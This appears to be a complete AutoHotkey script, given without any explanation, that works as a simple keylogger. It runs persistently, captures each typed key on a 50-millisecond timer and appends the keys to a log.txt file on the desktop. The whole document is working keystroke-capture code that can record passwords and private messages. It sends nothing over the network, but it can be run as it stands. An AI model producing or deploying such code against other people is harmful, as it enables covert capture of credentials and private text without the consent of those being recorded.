#Persistent
SetTimer, LogKeys, 50
return

LogKeys:
Input, key, L1, {Enter}{Esc}{Ctrl}{Alt}{Shift}{LWin}{RWin}
if ErrorLevel = NewInput
    return
FileAppend, %key%, %A_Desktop%\log.txt
return
